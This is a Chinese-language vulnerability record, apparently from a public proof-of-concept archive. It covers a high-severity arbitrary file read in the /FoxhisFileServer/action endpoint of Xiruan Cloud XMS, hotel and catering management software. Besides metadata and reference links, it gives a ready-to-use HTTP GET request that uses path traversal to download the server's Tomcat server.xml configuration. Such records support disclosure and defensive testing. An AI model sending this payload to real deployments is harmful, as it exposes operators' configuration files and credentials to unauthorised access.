---
title: 西软云XMS /FoxhisFileServer/action 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 西软云XMS
published: '2025-11-21'
poc: Public
language: http
source: https://gobysec.net/updates#Xiruan
biupoc_url: https://poc.biu.life/ti/E-8al_fhxhIrUqRHNZfttWXtZ0HH2igzKEahk5q5sW5-qclgcVq7212YBygSYkM3Mi4P6ANAP-eUB9MKlmfx4PAuPlWTGtYK7wPsN-7cS0HjJ0Q
references:
- https://www.gm7.org/archives/16608
- https://cn-sec.com/archives/4695216.html
- https://www.gm7.org/archives/16345
- https://security.zone.ci/vulns/msec/307809.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%A5%BF%E8%BD%AF%E4%BA%91/%E8%A5%BF%E8%BD%AF%E4%BA%91XMS%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E.md
---

# 西软云XMS /FoxhisFileServer/action 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E-8al_fhxhIrUqRHNZfttWXtZ0HH2igzKEahk5q5sW5-qclgcVq7212YBygSYkM3Mi4P6ANAP-eUB9MKlmfx4PAuPlWTGtYK7wPsN-7cS0HjJ0Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：西软云XMS
- **收录日期**：2025-11-21
- **PoC 状态**：Public

## 描述

西软云XMS是一款企业管理软件，广泛应用于酒店、餐饮等行业。该漏洞存在于/FoxhisFileServer/action接口中，攻击者可以通过构造恶意请求读取服务器上的任意文件，可能导致敏感信息泄露，例如系统配置文件、用户凭据等。

## PoC

```http
GET /FoxhisFileServer/action?method=download&filename=/../../../../../../../../../../../../tomcat/conf/server.xml HTTP/1.1
```

独立文件：[`pocs/2025/2025_西软云xms-foxhisfileserver-action-文件读取漏洞.http`](../../pocs/2025/2025_西软云xms-foxhisfileserver-action-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Xiruan
- https://www.gm7.org/archives/16608
- https://cn-sec.com/archives/4695216.html
- https://www.gm7.org/archives/16345
- https://security.zone.ci/vulns/msec/307809.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%A5%BF%E8%BD%AF%E4%BA%91/%E8%A5%BF%E8%BD%AF%E4%BA%91XMS%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E.md
